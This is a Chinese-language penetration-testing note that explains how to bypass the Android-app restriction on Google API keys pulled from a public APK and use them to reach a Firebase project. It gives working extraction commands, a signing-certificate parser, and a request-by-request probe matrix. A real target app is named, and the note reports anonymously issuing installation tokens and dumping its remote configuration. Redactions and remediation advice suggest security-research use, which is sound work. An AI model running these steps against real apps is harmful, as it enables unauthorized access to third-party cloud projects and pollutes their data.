# Google API Key「Android 应用」限制绕过 → 未授权访问 Firebase 项目

> 本文 key / refreshToken / JWT 均已脱敏。复现时按第 2 节从目标 APK 现场提取，不要向本文找原值。

## 0. 一句话结论

APK 内置的 Google API Key 若只配置了「Android 应用」限制（包名 + 签名证书 SHA-1），该限制**不是安全边界**：
两个要素都能从同一个公开 APK 里取到，补两个请求头即可把 Key 变成可用的项目凭据。
绕过只解决"能不能调用"，能拿到什么取决于 Key 的 **API 限制白名单** 与**项目已启用的服务**。

## 1. 前置条件

- 持有目标 Android APK（官方商店/官网下载即可，无需逆向到源码级）
- 出网可访问 `*.googleapis.com`（本环境经平台代理，TLS 被中间人 → requests `verify=False` 或 curl `-k`）
- 无需任何 Google 账号、OAuth、登录态
- 全程只读，唯一写操作是 Firebase Installations 创建一条安装记录（见 3.2 注意）

## 2. 从 APK 取「三件套」

### 2.1 API Key（明文在 resources.arsc / dex 字符串里）

```bash
python -c "import re;print(set(re.findall(rb'AIza[0-9A-Za-z_\-]{35}',open('app.apk','rb').read())))"
# 或：strings app.apk | grep -o 'AIza[0-9A-Za-z_-]\{35\}' | sort -u
```

### 2.2 包名

```bash
aapt dump badging app.apk | head -1        # package: name='com.example.app'
```

### 2.3 签名证书 SHA-1（APK Signing Block v2/v3）

关键点：**块尾是 EOCD+16 处的 central directory offset，不是 EOCD 位置本身**。用错会在
`start = cd_off - 8 - sz` 处算出负数并 `NameError: START is not defined`（本仓库旧脚本踩过）。

```python
# apksig_sha1.py  —— 实测于 60MB 商业 APK，v2 与 v3.1 结果一致
import struct, hashlib, sys
d = open(sys.argv[1] if len(sys.argv) > 1 else "app.apk", "rb").read()
eocd   = d.rfind(b"PK\x05\x06")
cd_off = struct.unpack("<I", d[eocd+16:eocd+20])[0]          # central directory offset
sz     = struct.unpack("<Q", d[cd_off-24:cd_off-16])[0]
start  = cd_off - 8 - sz
assert d[start:start+8] == struct.pack("<Q", sz), "size field self-len mismatch"
assert d[cd_off-16:cd_off] == b"APK Sig Block 42", "footer magic missing"

def get(bid):
    q, end = start+8, cd_off-24
    while q < end:
        l = struct.unpack("<Q", d[q:q+8])[0]
        i = struct.unpack("<I", d[q+8:q+12])[0]
        if i == bid:
            return d[q+12:q+8+l]
        q += 8 + l

def lp(b, o):                        # length-prefixed (u32 LE)
    l = struct.unpack("<I", b[o:o+4])[0]
    return b[o+4:o+4+l], o+4+l

for bid, name in ((0x7109871a, "v2"), (0x1b93ad61, "v3"), (0xf05368c0, "v3.1")):
    v = get(bid)
    if not v:
        continue
    signers, _ = lp(v, 0)
    signer,  _ = lp(signers, 0)
    sd,      _ = lp(signer, 0)
    _, o       = lp(sd, 0)           # 跳过 digests
    certs, o   = lp(sd, o)           # 证书链
    off = 0
    while off < len(certs):
        cert, off = lp(certs, off)
        print(name, "cert len", len(cert), "SHA1", hashlib.sha1(cert).hexdigest().upper())
```

实测输出（TradingView APK）：

```
v2    cert len 1419 SHA1 ECD756D635373C9D2C16BD6352C7C579D7084CF0
v3.1  cert len 1419 SHA1 ECD756D635373C9D2C16BD6352C7C579D7084CF0
```

限制校验用的是**叶证书** SHA-1（若证书链含中间证书，会多打印一条，别取错；本样本另有中间证书
SHA-1 `BB36DDBBECD2361A4EE3C6F7FA8F67DDFB425BAC`，Google 不认它）。
备选：`keytool -printcert -jarfile app.apk`（仅对带 JAR 签名的 APK 有效，v2-only 签名会失败）。

请求头格式：`X-Android-Cert` 用 SHA-1 大写、无冒号；`X-Android-Package` 为完整包名。

## 3. 探针矩阵（补头后逐个打）

通用头部（下称 `H`）：

```
X-Android-Package: <package>
X-Android-Cert: <SHA1_HEX_UPPER>
```

项目号/项目 ID 的来源：错误体 `metadata.consumer`（`projects/<num>`）、`metadata.methodName`、
以及 RTDB 主机名 `<projectId>.firebaseio.com`。

### 3.1 身份校验对照（必须先做，用于证伪）

```http
GET /identitytoolkit/v3/relyingparty/getProjectConfig?key=<KEY> HTTP/1.1
Host: www.googleapis.com
```

- 不带头 → `403 {"reason":"API_KEY_ANDROID_APP_BLOCKED","metadata":{"androidPackage":"<empty>"}}`
- 带上 H → 限制通过，错误变成方法级：`403 API_KEY_SERVICE_BLOCKED`（`service=identitytoolkit.googleapis.com`）

**判据**：错误码从 `API_KEY_ANDROID_APP_BLOCKED` 变为 `API_KEY_SERVICE_BLOCKED` = 限制已被公开信息满足。
若不带任何头也能 200，则说明 Key 根本没配 Android 限制，「绕过」结论不成立。

### 3.2 Firebase Installations（可写，能拿安装级 JWT）

```http
POST /v1/projects/<PROJECT_NUMBER>/installations?key=<KEY> HTTP/1.1
Host: firebaseinstallations.googleapis.com
Content-Type: application/json
X-Android-Package: <package>
X-Android-Cert: <SHA1_HEX_UPPER>

{"appId":"1:<PROJECT_NUMBER>:android:0000000000000000000000","authVersion":"FIS_v2","fid":"x","sdkVersion":"a:17.0.0"}
```

实测 200：

```json
{"name":"projects/<num>/installations/<FID>","fid":"<FID>",
 "refreshToken":"<REDACTED>",
 "authToken":{"token":"<JWT, alg=ES256, payload.projectNumber=<num>>","expiresIn":"604800s"}}
```

注意：
- 传入全 0 的占位 `appId` 仍被签发 → 服务端不校验 appId 归属，可直接匿名制造安装身份。
- 这是**写操作**（在项目里留下 installation 记录），生产目标上不要循环/批量打，每次用一次性 `fid`。
- `refreshToken` / `authToken` 已脱敏；它们可换 7 天有效的安装级凭据，属真实凭据。

### 3.3 Firebase Remote Config（全量读）

```http
POST /v1/projects/<PROJECT_NUMBER>/namespaces/firebase:fetch?key=<KEY> HTTP/1.1
Host: firebaseremoteconfig.googleapis.com
Content-Type: application/json
X-Android-Package: <package>
X-Android-Cert: <SHA1_HEX_UPPER>

{"appInstanceId":"probe-0001","appId":"1:<PROJECT_NUMBER>:android:0000000000000000000000"}
```

实测 200：`{"entries":{...}}`，149 条 / 14,172 字节，含 AB 实验分组（`abgroup_*`）、
广告 URL 白名单（`an_ads_url_regex`）、活动开关（`an_year_results_2024`）等客户端行为策略。
`appInstanceId` 随便是任意非空串，服务端不校验。

### 3.4 其余面（一并探，决定影响面上限）

| 面 | 请求 | 说明 |
|---|---|---|
| FCM registrations | `POST https://fcmregistrations.googleapis.com/v1/projects/<num>/registrations?key=<KEY>` + H | 过了 key 限制会返回参数级 400，可注册推送 token |
| Firebase Storage | `GET https://firebasestorage.googleapis.com/v0/b/<projectId>.appspot.com/o?key=<KEY>` + H | 400 `Listing objects ... disallowed for rules_version = 1` 说明 rules 引擎可达、桶存在 |
| Identity Toolkit | `POST https://identitytoolkit.googleapis.com/v1/accounts:sendVerificationCode?key=<KEY>` + H | 手机号验证码/账号查询通道 |
| securetoken | `POST https://securetoken.googleapis.com/v1/token?key=<KEY>` | 用 refreshToken 换 ID token |
| RTDB | `GET https://<projectId>.firebaseio.com/.json?key=<KEY>` | 或直接匿名 `.json` |
| Firestore | `GET https://firestore.googleapis.com/v1/projects/<projectId>/databases/(default)/documents` | |
| Hosting | `GET https://<projectId>.firebaseapp.com/__/firebase/init.json` | |
| GCS | `GET https://storage.googleapis.com/<bucket>` | |

## 4. 错误码判读表（省时间，别把"被白名单挡住"当成"没绕过"）

| 返回 | 含义 | 下一步 |
|---|---|---|
| `API_KEY_ANDROID_APP_BLOCKED` | 头没带 / 包名或证书指纹不对 | 检查 `X-Android-Cert` 是否大写无冒号、是否取叶证书 |
| `API_KEY_SERVICE_BLOCKED` | Android 限制已通过，但 Key 的 API 限制白名单不含该服务 | 换服务继续打；这条本身就是绕过成立的证据 |
| `SERVICE_DISABLED` | 白名单放行，但项目没启用该服务 | 该项目此面不可用 |
| `API_KEY_INVALID` / `API key not valid` | Key 已轮换/删除 | 结束 |
| `PERMISSION_DENIED` + rules 文案 | 已到业务 rules 层 | 转 rules 审计 |
| `423 ... has been deactivated` | RTDB 已停用 | 该面阴性 |
| `200` | 未授权可用 | 固证，落盘响应原文 |

## 5. 本样本的阴性边界（重要，避免把"没打到"写成"有洞"）

- `identitytoolkit` 全方法 `API_KEY_SERVICE_BLOCKED`：`GetProjectConfig` / `SignUp` /
  `SendVerificationCode` / `GetAccountInfo(lookup)` / `CreateAuthUri` / `SignInWithPhoneNumber`；
  `securetoken GrantToken` 同样 blocked。→ **拿不到用户手机号 / 账号数据**。
- RTDB `https://<projectId>.firebaseio.com/.json` → `423 {"error":"... has been deactivated."}`
- Firestore → `SERVICE_DISABLED`
- Hosting `__/firebase/init.json` → 404
- GCS 桶匿名 → `403 AccessDenied`
- 因此本凭据路径的影响面止于：安装身份签发、149 条远程配置、FCM 注册面、Storage rules 引擎可达。

> 结论写法：能证明的是"Key 有效 + 限制可绕过 + 若干服务未授权可达"；
> 不能证明的是"读取了用户手机号"。两者必须分开写。

## 6. 常见失败原因

1. **解析签名块报错/负 offset**：把 EOCD 位置当块尾。正确块尾 = `EOCD+16` 的 CD offset。
2. **证书取错**：取了中间证书或 v3 的 rotation 目标证书；限制校验只认叶证书。
3. **头值格式错**：`X-Android-Cert` 带冒号 / 小写 / 用 SHA-256；必须 SHA-1 大写无冒号。
4. **以为 403 就是打不动**：先分辨是 `ANDROID_APP_BLOCKED`、`SERVICE_BLOCKED` 还是业务层 403。
5. **代理/TLS**：经中间人代理时需 `-k` / `verify=False`，否则连接层失败会被误判为 Key 失效。
6. **拿 Installations 当读接口反复打**：它是写操作，会污染项目安装记录。

## 7. 影响与修复（写给目标方）

- 影响：绕过 Android 限制后可匿名签发 Firebase Installation（7 天安装级 JWT）、读取全部远程配置
  （灰度/AB/广告策略）、触达 FCM 注册与 Storage rules 引擎；可用于污染安装记录、伪造与官方一致的
  响应做钓鱼。
- 修复：轮换该 Key；在 Google Cloud Console 为移动端 Key 配「API 限制」白名单（只留业务实际调用的
  API），而不是只靠「Android 应用」限制；对 Remote Config 敏感开关考虑服务端下发。

## 8. 溯源

2026-11-05，ARTEX Windows 执行机，工具：python313 + requests（verify=False，经平台 HTTP 代理）/ curl 8.21；
APK 60,277,712 字节。云 API 调用不进 HTTP 流量库，故无 traffic_refs，请求/响应原文见本条与原始
`remoteconfig_dump.json`、`api_probe*.py`。证书提取脚本 `apksig_sha1.py` 于本条整理时重跑复现。